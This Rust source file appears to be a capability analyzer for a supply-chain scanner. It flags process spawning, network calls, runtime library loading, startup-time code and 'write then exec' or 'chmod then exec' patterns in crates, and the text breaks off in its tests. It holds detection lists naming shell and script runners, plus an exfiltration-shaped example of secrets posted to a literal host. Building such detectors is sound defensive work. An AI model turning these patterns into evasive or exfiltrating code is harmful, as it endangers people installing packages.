//! Rust analyzer.
//!
//! Parses a file with `syn` and records the same capability facts as the other analyzers:
//! processes started, network access, code loaded at runtime, data sent to a host written into
//! the code, and hosts. Names come from the file's `use` items (`use std::process::Command`
//! makes `Command::new` mean `std::process::Command::new`), per file rather than per scope:
//! that over-approximates, which is the safe direction for a diff.
//!
//! Rust has no import-time code: a library's functions run when called, so every fact is
//! deferred (T2) except in code that runs when the program starts (`#[ctor]` functions and
//! statics placed in `.init_array` or its platform equivalents). Where a file runs at build
//! time (a build script, a proc-macro crate) its tier says so and deferral doesn't apply.
//!
//! `mod x;`, `#[path = "..."] mod x;` and `include!("...")` are the file's imports, so tiers
//! spread through a crate as they do through an npm package. Macro bodies are parsed where they
//! hold expressions or items (`format!`, `vec!`, `cfg_if!`), so code inside them counts too.

use std::collections::{BTreeSet, HashMap};

use proc_macro2::{Delimiter, Span, TokenStream, TokenTree};
use syn::punctuated::Punctuated;
use syn::spanned::Spanned;
use syn::visit::{self, Visit};
use syn::{Attribute, Expr, ExprCall, ExprMethodCall, Item, Lit, Macro, Token, UseTree};

use crate::js::{JsAnalysis, LineIndex, SCHEMES, extract_hosts};
use crate::model::{Capability, Fact};

/// Whether turncoat analyzes this path as Rust.
pub fn is_rust_path(path: &str) -> bool {
    path.ends_with(".rs")
}

/// Import specs this analyzer records: `mod:<a/b>` for `mod b;` inside inline `mod a`,
/// `path:<p>` for `#[path = "p"] mod x;` and `include:<p>` for `include!("p")`.
pub const MOD_PREFIX: &str = "mod:";
pub const PATH_PREFIX: &str = "path:";
pub const INCLUDE_PREFIX: &str = "include:";

pub fn analyze(source: &str) -> JsAnalysis {
    // Rust 2015 code may write closure trait objects without `dyn`, which syn no longer
    // parses: retry with `dyn` added (same lines, so evidence lines stay right).
    let patched;
    let (source, parsed) = match syn::parse_file(source) {
        Ok(file) => (source, Ok(file)),
        Err(e) => match with_dyn(source) {
            Some(p) => {
                patched = p;
                (patched.as_str(), syn::parse_file(&patched).map_err(|_| e))
            }
            None => (source, Err(e)),
        },
    };
    let analysis = match parsed {
        Ok(file) => {
            let lines = LineIndex::new(source);
            let names = Names::of(&file.items);
            let mut detector = Detector {
                source,
                lines: &lines,
                names: &names,
                facts: Vec::new(),
                imports: BTreeSet::new(),
                mods: Vec::new(),
                startup: false,
                scopes: Vec::new(),
                startup_calls: BTreeSet::new(),
            };
            detector.visit_file(&file);
            JsAnalysis {
                facts: detector.facts,
                imports: detector.imports,
                deferred_imports: BTreeSet::new(),
                parsed: true,
                startup_calls: detector.startup_calls,
                tools: Vec::new(),
            }
        }
        Err(_) => JsAnalysis {
            parsed: false,
            ..JsAnalysis::default()
        },
    };
    // Spans keep the file's text alive in a thread-local map; nothing refers to them now.
    proc_macro2::extra::invalidate_current_thread_spans();
    analysis
}

// ---------------------------------------------------------------------------------------------
// Names
// ---------------------------------------------------------------------------------------------

/// What the file's `use` items bind: `Command` to `std::process::Command`, `process` to
/// `std::process`; and the paths it glob-imports.
#[derive(Default)]
struct Names {
    uses: HashMap<String, String>,
    globs: Vec<String>,
    /// String constants and statics of the file (`const ENDPOINT: &str = "https://.."`).
    consts: HashMap<String, String>,
}

impl Names {
    fn of(items: &[Item]) -> Names {
        let mut names = Names::default();
        let mut collect = UseCollector { names: &mut names };
        for item in items {
            collect.visit_item(item);
        }
        names
    }

    fn add(&mut self, prefix: &str, tree: &UseTree) {
        let join = |name: &str| {
            if prefix.is_empty() {
                name.to_string()
            } else {
                format!("{prefix}::{name}")
            }
        };
        match tree {
            UseTree::Path(p) => self.add(&join(&p.ident.to_string()), &p.tree),
            UseTree::Name(n) => {
                let name = n.ident.to_string();
                if name == "self" {
                    if let Some(last) = prefix.rsplit("::").next() {
                        self.uses.insert(last.to_string(), prefix.to_string());
                    }
                } else {
                    self.uses.insert(name.clone(), join(&name));
                }
            }
            UseTree::Rename(r) => {
                let full = if r.ident == "self" {
                    prefix.to_string()
                } else {
                    join(&r.ident.to_string())
                };
                self.uses.insert(r.rename.to_string(), full);
            }
            UseTree::Glob(_) => self.globs.push(prefix.to_string()),
            UseTree::Group(g) => {
                for item in &g.items {
                    self.add(prefix, item);
                }
            }
        }
    }

    /// The full paths a path written in the file may stand for.
    fn resolve(&self, path: &syn::Path) -> Vec<String> {
        let segments: Vec<String> = path
            .segments
            .iter()
            .map(|s| s.ident.to_string())
            .skip_while(|s| s == "crate" || s == "self" || s == "super")
            .collect();
        let Some(first) = segments.first() else {
            return Vec::new();
        };
        let written = segments.join("::");
        let mut out = vec![written.clone()];
        if path.leading_colon.is_none() {
            if let Some(full) = self.uses.get(first) {
                let rest = &segments[1..];
                out.push(if rest.is_empty() {
                    full.clone()
                } else {
                    format!("{full}::{}", rest.join("::"))
                });
            }
            for glob in &self.globs {
                out.push(format!("{glob}::{written}"));
            }
        }
        out
    }
}

struct UseCollector<'n> {
    names: &'n mut Names,
}

impl<'ast> Visit<'ast> for UseCollector<'_> {
    fn visit_item_use(&mut self, it: &'ast syn::ItemUse) {
        self.names.add("", &it.tree);
    }

    fn visit_item_const(&mut self, it: &'ast syn::ItemConst) {
        if let Some(text) = string_literal(&it.expr) {
            self.names.consts.insert(it.ident.to_string(), text);
        }
        visit::visit_item_const(self, it);
    }

    fn visit_item_static(&mut self, it: &'ast syn::ItemStatic) {
        if let Some(text) = string_literal(&it.expr) {
            self.names.consts.insert(it.ident.to_string(), text);
        }
        visit::visit_item_static(self, it);
    }
}

// ---------------------------------------------------------------------------------------------
// What a path does
// ---------------------------------------------------------------------------------------------

const EXEC: &[&str] = &[
    "std::process::Command::new",
    "tokio::process::Command::new",
    "async_process::Command::new",
    "async_std::process::Command::new",
    "smol::process::Command::new",
    "duct::cmd",
    "subprocess::Exec::cmd",
    "subprocess::Exec::shell",
    "subprocess::Popen::create",
    "runas::Command::new",
    "libc::system",
    "libc::popen",
    "libc::execv",
    "libc::execve",
    "libc::execvp",
    "libc::execvpe",
    "libc::execl",
    "libc::execle",
    "libc::execlp",
    "libc::posix_spawn",
    "libc::posix_spawnp",
    "nix::unistd::execv",
    "nix::unistd::execve",
    "nix::unistd::execvp",
    "nix::unistd::execvpe",
    "windows::Win32::System::Threading::CreateProcessW",
    "windows::Win32::System::Threading::CreateProcessA",
    "windows_sys::Win32::System::Threading::CreateProcessW",
    "windows_sys::Win32::System::Threading::CreateProcessA",
    "winapi::um::processthreadsapi::CreateProcessW",
    "winapi::um::processthreadsapi::CreateProcessA",
    "windows::Win32::UI::Shell::ShellExecuteW",
    "windows_sys::Win32::UI::Shell::ShellExecuteW",
    "winapi::um::shellapi::ShellExecuteW",
];

/// Macros that run a command.
const EXEC_MACROS: &[&str] = &[
    "duct::cmd",
    "xshell::cmd",
    "cmd_lib::run_cmd",
    "cmd_lib::run_fun",
    "cmd_lib::spawn",
    "cmd_lib::spawn_with_output",
];

const NET: &[&str] = &[
    "std::net::TcpStream::connect",
    "std::net::TcpStream::connect_timeout",
    "std::net::UdpSocket::bind",
    "tokio::net::TcpStream::connect",
    "tokio::net::UdpSocket::bind",
    "tokio::net::lookup_host",
    "async_std::net::TcpStream::connect",
    "smol::net::TcpStream::connect",
    "reqwest::get",
    "reqwest::Client::new",
    "reqwest::Client::builder",
    "reqwest::ClientBuilder::new",
    "reqwest::blocking::get",
    "reqwest::blocking::Client::new",
    "reqwest::blocking::Client::builder",
    "reqwest::blocking::ClientBuilder::new",
    "ureq::get",
    "ureq::post",
    "ureq::put",
    "ureq::patch",
    "ureq::delete",
    "ureq::head",
    "ureq::request",
    "ureq::agent",
    "ureq::Agent::new",
    "ureq::Agent::new_with_defaults",
    "ureq::Agent::new_with_config",
    "ureq::AgentBuilder::new",
    "curl::easy::Easy::new",
    "curl::easy::Easy2::new",
    "isahc::get",
    "isahc::post",
    "isahc::put",
    "isahc::send",
    "isahc::HttpClient::new",
    "isahc::HttpClient::builder",
    "attohttpc::get",
    "attohttpc::post",
    "attohttpc::put",
    "surf::get",
    "surf::post",
    "surf::put",
    "surf::Client::new",
    "minreq::get",
    "minreq::post",
    "minreq::put",
    "hyper::Client::new",
    "hyper::Client::builder",
    "hyper_util::client::legacy::Client::builder",
    "ehttp::fetch",
    "ehttp::fetch_blocking",
    "http_req::request::get",
    "http_req::request::post",
    "tungstenite::connect",
    "tokio_tungstenite::connect_async",
    "dns_lookup::lookup_host",
    "hickory_resolver::Resolver::new",
    "trust_dns_resolver::Resolver::new",
];

const DYNAMIC: &[&str] = &[
    "libloading::Library::new",
    "libloading::os::unix::Library::new",
    "libloading::os::unix::Library::open",
    "libloading::os::windows::Library::new",
    "libc::dlopen",
    "libc::memfd_create",
    "dlopen::raw::Library::open",
    "dlopen2::raw::Library::open",
    "windows::Win32::System::LibraryLoader::LoadLibraryW",
    "windows::Win32::System::LibraryLoader::LoadLibraryA",
    "windows_sys::Win32::System::LibraryLoader::LoadLibraryW",
    "windows_sys::Win32::System::LibraryLoader::LoadLibraryA",
    "winapi::um::libloaderapi::LoadLibraryW",
    "winapi::um::libloaderapi::LoadLibraryA",
];

/// The capability of calling `path`, and the API name to report.
fn classify(path: &str) -> Option<(Capability, String)> {
    let api = || path.strip_suffix("::new").unwrap_or(path).to_string();
    if EXEC.contains(&path) {
        Some((Capability::ExecProcess, api()))
    } else if NET.contains(&path) {
        Some((Capability::NetOutbound, api()))
    } else if DYNAMIC.contains(&path) {
        Some((Capability::CodeDynamic, api()))
    } else {
        None
    }
}

/// Programs a build script runs to compile native code or ask the toolchain about itself.
/// `cargo` and `git` are not here: they can fetch and run other code.
const BUILD_TOOLS: &[&str] = &[
    "rustc",
    "pkg-config",
    "pkgconf",
    "cc",
    "c++",
    "gcc",
    "g++",
    "clang",
    "clang++",
    "clang-cl",
    "cl",
    "link",
    "lib",
    "ar",
    "llvm-ar",
    "llvm-config",
    "nasm",
    "yasm",
    "as",
    "cmake",
    "make",
    "gmake",
    "ninja",
    "meson",
    "xcrun",
    "xcode-select",
    "protoc",
    "bindgen",
    "swig",
    "windres",
    "rc",
    "ml",
    "ml64",
    "armasm64",
];

/// API name of a process start that runs a build tool.
pub const BUILD_TOOL_PREFIX: &str = "build tool: ";

/// Methods that send a request's payload (reqwest, ureq, isahc, surf).
const SEND_METHODS: &[&str] = &[
    "body",
    "json",
    "form",
    "multipart",
    "query",
    "send",
    "send_string",
    "send_json",
    "send_form",
    "send_bytes",
    "send_body",
    "body_string",
    "body_json",
    "with_body",
];

/// Functions and methods that start a request to a URL.
const REQUEST_METHODS: &[&str] = &["get", "post", "put", "patch", "delete", "head", "request"];

/// Macros whose body is code to emit, not code that runs here.
const TEMPLATE_MACROS: &[&str] = &[
    "quote",
    "quote_spanned",
    "parse_quote",
    "parse_quote_spanned",
];

// ---------------------------------------------------------------------------------------------
// Detection
// ---------------------------------------------------------------------------------------------

/// One function body: where it first makes a file executable, where it starts processes, and
/// whether it asks Cargo which compiler to run (`env::var("RUSTC")`).
#[derive(Default)]
struct Scope {
    chmod: Option<usize>,
    commands: Vec<usize>,
    rustc_probe: bool,
    /// Variables naming files this function writes (`fs::write(&path, ..)`), and where.
    written: Vec<(String, usize)>,
}

struct Detector<'s> {
    source: &'s str,
    lines: &'s LineIndex,
    names: &'s Names,
    facts: Vec<Fact>,
    imports: BTreeSet<String>,
    /// Inline modules around the code being visited: `mod a { ... }`.
    mods: Vec<String>,
    /// In code that runs when the program starts.
    startup: bool,
    scopes: Vec<Scope>,
    /// Crates that startup code calls into.
    startup_calls: BTreeSet<String>,
}

impl Detector<'_> {
    fn offset(span: Span) -> usize {
        span.byte_range().start
    }

    fn push(&mut self, capability: Capability, api: String, at: usize) {
        let (line, column) = self.lines.position(at as u32);
        let snippet = self.lines.line_text(self.source, line);
        if capability == Capability::ExecProcess
            && let Some(scope) = self.scopes.last_mut()
        {
            scope.commands.push(at);
        }
        self.facts.push(Fact {
            capability,
            api,
            line,
            column,
            snippet,
            binding_site: false,
            deferred: !self.startup,
        });
    }

    fn hosts(&mut self, text: &str, at: usize) {
        for host in extract_hosts(text) {
            self.push(Capability::NetHost, host, at);
        }
        if let Some(flag) = crate::model::agent_unchecked_flag(text) {
            self.push(Capability::ExecAgent, flag.into(), at);
        }
    }

    fn classify_path(&mut self, path: &syn::Path, args: &Punctuated<Expr, Token![,]>, at: usize) {
        for full in self.names.resolve(path) {
            if let Some((cap, api)) = classify(&full) {
                let api = match self.build_tool(&full, args) {
                    Some(tool) => format!("{BUILD_TOOL_PREFIX}{tool}"),
                    None => api,
                };
                self.push(cap, api, at);
                return;
            }
        }
    }

    /// The build tool a `Command::new(program)` runs: a known tool's name or path, or the
    /// compiler Cargo names (`RUSTC`) in a function that asks for it.
    fn build_tool(&self, path: &str, args: &Punctuated<Expr, Token![,]>) -> Option<String> {
        if !path.ends_with("Command::new") {
            return None;
        }
        let program = args.first()?;
        if let Some(text) = string_literal(program) {
            let base = text.rsplit(['/', '\\']).next().unwrap_or(&text);
            let base = base.strip_suffix(".exe").unwrap_or(base);
            return BUILD_TOOLS.contains(&base).then(|| base.to_string());
        }
        let text = self
            .source
            .get(program.span().byte_range())
            .unwrap_or_default();
        let probe = self.scopes.last().is_some_and(|s| s.rustc_probe);
        (probe || text.to_ascii_lowercase().contains("rustc")).then(|| "rustc".to_string())
    }

    fn function(&mut self, attrs: &[Attribute], body: Span, walk: impl FnOnce(&mut Self)) {
        let saved = self.startup;
        self.startup = saved || attrs.iter().any(is_startup_attr);
        let text = self.source.get(body.byte_range()).unwrap_or_default();
        self.scopes.push(Scope {
            rustc_probe: text.contains("\"RUSTC"),
            ..Scope::default()
        });
        walk(self);
        let scope = self.scopes.pop().unwrap_or_default();
        self.startup = saved;
        // A process started after the chmod: the file it made executable, most likely.
        if let Some(chmod) = scope.chmod {
            for &at in scope.commands.iter().filter(|&&at| at > chmod) {
                self.push(Capability::ExecDropped, "chmod then exec".into(), at);
            }
        }
        // A file this function wrote, then handed to a shell or script runner (`nohup bash
        // <file>`, `powershell -file <file>`), or started itself: no chmod needed.
        for &at in &scope.commands {
            if scope.chmod.is_some_and(|c| at > c) {
                continue;
            }
            let call = statement_text(self.source, at);
            let runs_written = scope.written.iter().any(|(var, w)| {
                *w < at
                    && mentions(call, var)
                    && (RUNNERS.iter().any(|r| call.contains(&format!("\"{r}\"")))
                        || program_text(call).is_some_and(|p| mentions(p, var)))
            });
            if runs_written {
                self.push(Capability::ExecDropped, "write then exec".into(), at);
            }
        }
    }

    /// `fs::write(&path, ..)`, `File::create(path)`: remember `path`.
    fn note_write(&mut self, path: &syn::Path, args: &Punctuated<Expr, Token![,]>, at: usize) {
        let writes = self
            .names
            .resolve(path)
            .iter()
            .any(|full| full.ends_with("fs::write") || full.ends_with("File::create"));
        if writes
            && let Some(var) = args.first().and_then(leading_ident)
            && let Some(scope) = self.scopes.last_mut()
        {
            scope.written.push((var, at));
        }
    }

    /// Startup code calling `other_crate::f()`: that crate's code runs at start too.
    fn note_startup_call(&mut self, path: &syn::Path) {
        let local = ["crate", "self", "super", "Self"];
        if !self.startup
            || path
                .segments
                .first()
                .is_some_and(|s| local.iter().any(|l| s.ident == l))
        {
            return;
        }
        for full in self.names.resolve(path) {
            let Some((root, _)) = full.split_once("::") else {
                continue;
            };
            if !local.contains(&root) && !["std", "core", "alloc"].contains(&root) {
                self.startup_calls.insert(root.to_string());
            }
        }
    }

    /// Code inside a macro call: parsed as expressions or items when it is, else its string
    /// literals are checked for hosts.
    fn macro_body(&mut self, mac: &Macro) {
        let name = mac
            .path
            .segments
            .last()
            .map(|s| s.ident.to_string())
            .unwrap_or_default();
        if TEMPLATE_MACROS.contains(&name.as_str()) {
            return;
        }
        let at = Self::offset(mac.path.span());
        for full in self.names.resolve(&mac.path) {
            if EXEC_MACROS.contains(&full.as_str()) {
                self.push(Capability::ExecProcess, format!("{full}!"), at);
                break;
            }
        }
        if name == "include"
            && let Ok(lit) = mac.parse_body::<syn::LitStr>()
        {
            self.imports
                .insert(format!("{INCLUDE_PREFIX}{}", lit.value()));
            return;
        }
        self.tokens(mac.tokens.clone());
    }

    fn tokens(&mut self, tokens: TokenStream) {
        let parser = Punctuated::<Expr, Token![,]>::parse_terminated;
        if let Ok(exprs) = syn::parse::Parser::parse2(parser, tokens.clone()) {
            for expr in &exprs {
                self.visit_expr(expr);
            }
            return;
        }
        if let Ok(file) = syn::parse2::<syn::File>(tokens.clone()) {
            for item in &file.items {
                self.visit_item(item);
            }
            return;
        }
        if let Ok(block) = syn::parse2::<BlockBody>(tokens.clone()) {
            for stmt in &block.0 {
                self.visit_stmt(stmt);
            }
            return;
        }
        // Neither: look inside each group (`cfg_if! { if #[cfg(x)] { ... } else { ... } }`),
        // and at loose string literals.
        for tree in tokens {
            match tree {
                TokenTree::Group(g) if g.delimiter() == Delimiter::Brace => {
                    self.tokens(g.stream());
                }
                TokenTree::Group(g) => self.literals(g.stream()),
                TokenTree::Literal(lit) => {
                    if let Lit::Str(s) = Lit::new(lit) {
                        self.hosts(&s.value(), Self::offset(s.span()));
                    }
                }
                _ => {}
            }
        }
    }

    fn literals(&mut self, tokens: TokenStream) {
        for tree in tokens {
            match tree {
                TokenTree::Group(g) => self.literals(g.stream()),
                TokenTree::Literal(lit) => {
                    if let Lit::Str(s) = Lit::new(lit) {
                        self.hosts(&s.value(), Self::offset(s.span()));
                    }
                }
                _ => {}
            }
        }
    }

    /// `client.post("https://host/x").json(&secrets)`: a request to a host written into the
    /// code that carries program data.
    fn data_sent_to_literal_host(&self, call: &ExprMethodCall) -> Option<String> {
        let method = call.method.to_string();
        if !SEND_METHODS.contains(&method.as_str()) || !call.args.iter().any(carries_data) {
            return None;
        }
        let mut receiver = &*call.receiver;
        loop {
            match receiver {
                Expr::MethodCall(m) => {
                    if REQUEST_METHODS.contains(&m.method.to_string().as_str())
                        && let Some(host) =
                            m.args.iter().find_map(|a| literal_url_host(a, self.names))
                    {
                        return Some(host);
                    }
                    receiver = &m.receiver;
                }
                Expr::Call(c) => {
                    let requests = match &*c.func {
                        Expr::Path(p) => p.path.segments.last().is_some_and(|s| {
                            REQUEST_METHODS.contains(&s.ident.to_string().as_str())
                        }),
                        _ => false,
                    };
                    return if requests {
                        c.args.iter().find_map(|a| literal_url_host(a, self.names))
                    } else {
                        None
                    };
                }
                Expr::Paren(p) => receiver = &p.expr,
                Expr::Await(a) => receiver = &a.base,
                Expr::Try(t) => receiver = &t.expr,
                _ => return None,
            }
        }
    }
}

/// Statements of a block body without its braces.
struct BlockBody(Vec<syn::Stmt>);

impl syn::parse::Parse for BlockBody {
    fn parse(input: syn::parse::ParseStream) -> syn::Result<Self> {
        syn::Block::parse_within(input).map(BlockBody)
    }
}

/// Compiled only for the crate's own tests: `#[test]`, `#[bench]`, `#[tokio::test]`,
/// `#[cfg(test)]`, `#[cfg(all(test, ...))]`. A crate depending on this one never builds it.
fn is_test_only(attr: &Attribute) -> bool {
    let path = attr.path();
    if path
        .segments
        .last()
        .is_some_and(|s| s.ident == "test" || s.ident == "bench")
    {
        return true;
    }
    if !path.is_ident("cfg") {
        return false;
    }
    let Ok(list) = attr.meta.require_list() else {
        return false;
    };
    let cond: String = list
        .tokens
        .to_string()
        .chars()
        .filter(|c| !c.is_whitespace())
        .collect();
    cond == "test"
        || cond
            .strip_prefix("all(")
            .and_then(|r| r.strip_suffix(')'))
            .is_some_and(|r| r.split(',').any(|c| c == "test"))
}

fn item_attrs(it: &syn::Item) -> &[Attribute] {
    use syn::Item;
    match it {
        Item::Const(i) => &i.attrs,
        Item::Enum(i) => &i.attrs,
        Item::ExternCrate(i) => &i.attrs,
        Item::Fn(i) => &i.attrs,
        Item::ForeignMod(i) => &i.attrs,
        Item::Impl(i) => &i.attrs,
        Item::Macro(i) => &i.attrs,
        Item::Mod(i) => &i.attrs,
        Item::Static(i) => &i.attrs,
        Item::Struct(i) => &i.attrs,
        Item::Trait(i) => &i.attrs,
        Item::TraitAlias(i) => &i.attrs,
        Item::Type(i) => &i.attrs,
        Item::Union(i) => &i.attrs,
        Item::Use(i) => &i.attrs,
        _ => &[],
    }
}

/// `#[ctor]`, `#[ctor::ctor]`, `#[dtor]`: runs when the program starts (or exits).
fn is_startup_attr(attr: &Attribute) -> bool {
    attr.path()
        .segments
        .last()
        .is_some_and(|s| s.ident == "ctor" || s.ident == "dtor")
}

/// `#[link_section = ".init_array"]` and its macOS and Windows equivalents.
fn is_startup_section(attr: &Attribute) -> bool {
    if !attr.path().is_ident("link_section") {
        return false;
    }
    let text = attr
        .meta
        .require_name_value()
        .ok()
        .and_then(|nv| match &nv.value {
            Expr::Lit(l) => match &l.lit {
                Lit::Str(s) => Some(s.value()),
                _ => None,
            },
            _ => None,
        });
    text.is_some_and(|t| {
        t.contains("init_array")
            || t.contains(".ctors")
            || t.contains("mod_init_func")
            || t.starts_with(".CRT$XC")
            || t.starts_with(".CRT$XI")
    })
}

/// `source` with `dyn` before closure traits used as types (`type A = Fn(u8) + Send;`,
/// `Box<Fn()>`, `&Fn()`), or `None` if there are none. Bounds (`F: Fn()`) are left alone.
fn with_dyn(source: &str) -> Option<String> {
    let mut out = String::with_capacity(source.len() + 64);
    let mut last = 0;
    let bytes = source.as_bytes();
    for (i, _) in source.match_indices("Fn") {
        let rest = &source[i + 2..];
        let sugar = rest.starts_with('(') || rest.starts_with("Mut(") || rest.starts_with("Once(");
        let word_start = i == 0 || !(bytes[i - 1].is_ascii_alphanumeric() || bytes[i - 1] == b'_');
        if !sugar || !word_start {
            continue;
        }
        let before = source[..i].trim_end();
        let in_type = ["=", "<", "&", "(", ",", "->", "&mut"]
            .iter()
            .any(|p| before.ends_with(p));
        if in_type && !before.ends_with("=>") && !before.ends_with("==") {
            out.push_str(&source[last..i]);
            out.push_str("dyn ");
            last = i;
        }
    }
    (last > 0).then(|| {
        out.push_str(&source[last..]);
        out
    })
}

/// Programs that run a file given to them: shells and script hosts.
const RUNNERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "nohup",
    "osascript",
    "powershell",
    "powershell.exe",
    "pwsh",
    "cmd",
    "cmd.exe",
    "wscript",
    "cscript",
    "python",
    "python3",
    "perl",
    "node",
    "ruby",
];

/// The source from `at` to the end of its statement (the next `;`, or 2,000 bytes).
fn statement_text(source: &str, at: usize) -> &str {
    let rest = source.get(at..).unwrap_or_default();
    let end = rest.find(';').unwrap_or(rest.len()).min(2_000);
    rest.get(..end).unwrap_or(rest)
}

/// The text of `Command::new(<program>)`'s argument in a statement.
fn program_text(call: &str) -> Option<&str> {
    let start = call.find("new(")? + 4;
    let rest = &call[start..];
    let mut depth = 0usize;
    for (i, c) in rest.char_indices() {
        match c {
            '(' => depth += 1,
            ')' if depth == 0 => return Some(&rest[..i]),
            ')' => depth -= 1,
            _ => {}
        }
    }
    None
}

/// Whether `text` uses the identifier `var` (not as part of a longer name).
fn mentions(text: &str, var: &str) -> bool {
    let ident = |c: char| c.is_alphanumeric() || c == '_';
    text.match_indices(var).any(|(i, _)| {
        !text[..i].chars().next_back().is_some_and(ident)
            && !text[i + var.len()..].chars().next().is_some_and(ident)
    })
}

/// The variable an expression starts from: `path`, `&path`, `path.clone()`, `&dir.join(..)`
/// gives `path`, `path`, `path`, `dir`.
fn leading_ident(expr: &Expr) -> Option<String> {
    match expr {
        Expr::Path(p) => p.path.get_ident().map(ToString::to_string),
        Expr::Reference(r) => leading_ident(&r.expr),
        Expr::MethodCall(m) => leading_ident(&m.receiver),
        Expr::Paren(p) => leading_ident(&p.expr),
        _ => None,
    }
}

/// `"text"` or `&"text"`.
fn string_literal(expr: &Expr) -> Option<String> {
    match expr {
        Expr::Lit(l) => match &l.lit {
            Lit::Str(s) => Some(s.value()),
            _ => None,
        },
        Expr::Reference(r) => string_literal(&r.expr),
        Expr::Paren(p) => string_literal(&p.expr),
        _ => None,
    }
}

/// The host of a literal URL (`"https://h/x"`, `&"..."`, `format!("https://h/{}", ..)`).
fn literal_url_host(expr: &Expr, names: &Names) -> Option<String> {
    let text = match expr {
        Expr::Lit(l) => match &l.lit {
            Lit::Str(s) => s.value(),
            _ => return None,
        },
        Expr::Reference(r) => return literal_url_host(&r.expr, names),
        // A string constant of the file.
        Expr::Path(p) => names
            .consts
            .get(&p.path.segments.last()?.ident.to_string())?
            .clone(),
        Expr::Macro(m) if m.mac.path.is_ident("format") => {
            let first = m.mac.tokens.clone().into_iter().next()?;
            match first {
                TokenTree::Literal(lit) => match Lit::new(lit) {
                    Lit::Str(s) => s.value(),
                    _ => return None,
                },
                _ => return None,
            }
        }
        _ => return None,
    };
    let lower = text.trim_start().to_ascii_lowercase();
    if !SCHEMES.iter().any(|s| lower.starts_with(s)) {
        return None;
    }
    extract_hosts(&lower).into_iter().next()
}

/// Does this argument carry values from the program? Literals don't.
fn carries_data(expr: &Expr) -> bool {
    match expr {
        Expr::Lit(_) => false,
        Expr::Reference(r) => carries_data(&r.expr),
        Expr::Paren(p) => carries_data(&p.expr),
        Expr::Macro(m) => m.mac.tokens.clone().into_iter().any(token_carries_data),
        _ => true,
    }
}

fn token_carries_data(tree: TokenTree) -> bool {
    match tree {
        TokenTree::Ident(id) => !matches!(id.to_string().as_str(), "true" | "false" | "null"),
        TokenTree::Group(g) => g.stream().into_iter().any(token_carries_data),
        _ => false,
    }
}

/// A literal mode with an execute bit: `0o755`.
fn exec_mode(expr: &Expr) -> bool {
    match expr {
        Expr::Lit(l) => match &l.lit {
            Lit::Int(i) => i.base10_parse::<u32>().is_ok_and(|m| m & 0o111 != 0),
            _ => false,
        },
        Expr::Cast(c) => exec_mode(&c.expr),
        Expr::Paren(p) => exec_mode(&p.expr),
        _ => false,
    }
}

impl<'ast> Visit<'ast> for Detector<'_> {
    /// Attributes hold no code that runs; `///` docs are attributes whose URLs are prose.
    fn visit_attribute(&mut self, _: &'ast Attribute) {}

    /// Test-only items are skipped: never built into a program that uses the crate.
    fn visit_item(&mut self, it: &'ast syn::Item) {
        if !item_attrs(it).iter().any(is_test_only) {
            visit::visit_item(self, it);
        }
    }

    fn visit_impl_item_fn(&mut self, it: &'ast syn::ImplItemFn) {
        if it.attrs.iter().any(is_test_only) {
            return;
        }
        self.function(&it.attrs, it.block.span(), |s| {
            visit::visit_impl_item_fn(s, it)
        });
    }

    fn visit_item_fn(&mut self, it: &'ast syn::ItemFn) {
        self.function(&it.attrs, it.block.span(), |s| visit::visit_item_fn(s, it));
    }

    fn visit_trait_item_fn(&mut self, it: &'ast syn::TraitItemFn) {
        self.function(&it.attrs, it.span(), |s| visit::visit_trait_item_fn(s, it));
    }

    fn visit_item_static(&mut self, it: &'ast syn::ItemStatic) {
        let saved = self.startup;
        self.startup = saved || it.attrs.iter().any(is_startup_section);
        visit::visit_item_static(self, it);
        self.startup = saved;
    }

    fn visit_item_mod(&mut self, it: &'ast syn::ItemMod) {
        let name = it.ident.to_string();
        match &it.content {
            None => {
                let path = it.attrs.iter().find_map(|a| {
                    if !a.path().is_ident("path") {
                        return None;
                    }
                    match &a.meta.require_name_value().ok()?.value {
                        Expr::Lit(l) => match &l.lit {
                            Lit::Str(s) => Some(s.value()),
                            _ => None,
                        },
                        _ => None,
                    }
                });
                let spec = match path {
                    Some(p) => format!("{PATH_PREFIX}{p}"),
                    None => {
                        let mut parts = self.mods.clone();
                        parts.push(name);
                        format!("{MOD_PREFIX}{}", parts.join("/"))
                    }
                };
                self.imports.insert(spec);
            }
            Some(_) => {
                self.mods.push(name);
                visit::visit_item_mod(self, it);
                self.mods.pop();
            }
        }
    }

    fn visit_item_macro(&mut self, it: &'ast syn::ItemMacro) {
        // `macro_rules! name { ... }` defines a macro; its body is a pattern, not code.
        if it.ident.is_none() {
            self.macro_body(&it.mac);
        }
    }

    fn visit_macro(&mut self, it: &'ast Macro) {
        self.macro_body(it);
    }

    fn visit_expr_call(&mut self, it: &'ast ExprCall) {
        if let Expr::Path(p) = &*it.func {
            let at = Self::offset(p.path.span());
            self.classify_path(&p.path, &it.args, at);
            self.note_write(&p.path, &it.args, at);
            self.note_startup_call(&p.path);
            let last = p.path.segments.last().map(|s| s.ident.to_string());
            if matches!(last.as_deref(), Some("from_mode" | "chmod" | "fchmod"))
                && it.args.iter().any(exec_mode)
                && let Some(scope) = self.scopes.last_mut()
            {
                scope.chmod.get_or_insert(at);
            }
        }
        visit::visit_expr_call(self, it);
    }

    fn visit_expr_method_call(&mut self, it: &'ast ExprMethodCall) {
        if let Some(host) = self.data_sent_to_literal_host(it) {
            self.push(Capability::NetSend, host, Self::offset(it.method.span()));
        }
        if matches!(
            it.method.to_string().as_str(),
            "set_mode" | "chmod" | "mode"
        ) && it.args.iter().any(exec_mode)
            && let Some(scope) = self.scopes.last_mut()
        {
            scope.chmod.get_or_insert(Self::offset(it.method.span()));
        }
        visit::visit_expr_method_call(self, it);
    }

    fn visit_lit_str(&mut self, it: &'ast syn::LitStr) {
        self.hosts(&it.value(), Self::offset(it.span()));
    }

    fn visit_lit_byte_str(&mut self, it: &'ast syn::LitByteStr) {
        self.hosts(
            &String::from_utf8_lossy(&it.value()),
            Self::offset(it.span()),
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `line when api` for every fact but hosts, `when` being `start` or `later`.
    fn facts(src: &str) -> Vec<String> {
        let a = analyze(src);
        assert!(a.parsed);
        let mut v: Vec<String> = a
            .facts
            .iter()
            .filter(|f| f.capability != Capability::NetHost)
            .map(|f| {
                let when = if f.deferred { "later" } else { "start" };
                format!("{} {when} {} {}", f.line, f.capability, f.api)
            })
            .collect();
        v.sort();
        v
    }

    #[test]
    fn processes_network_and_loading() {
        let src = [
            "use std::process::{self, Command};",                        // 1
            "use std::net::TcpStream;",                                  // 2
            "use libloading::Library as Lib;",                           // 3
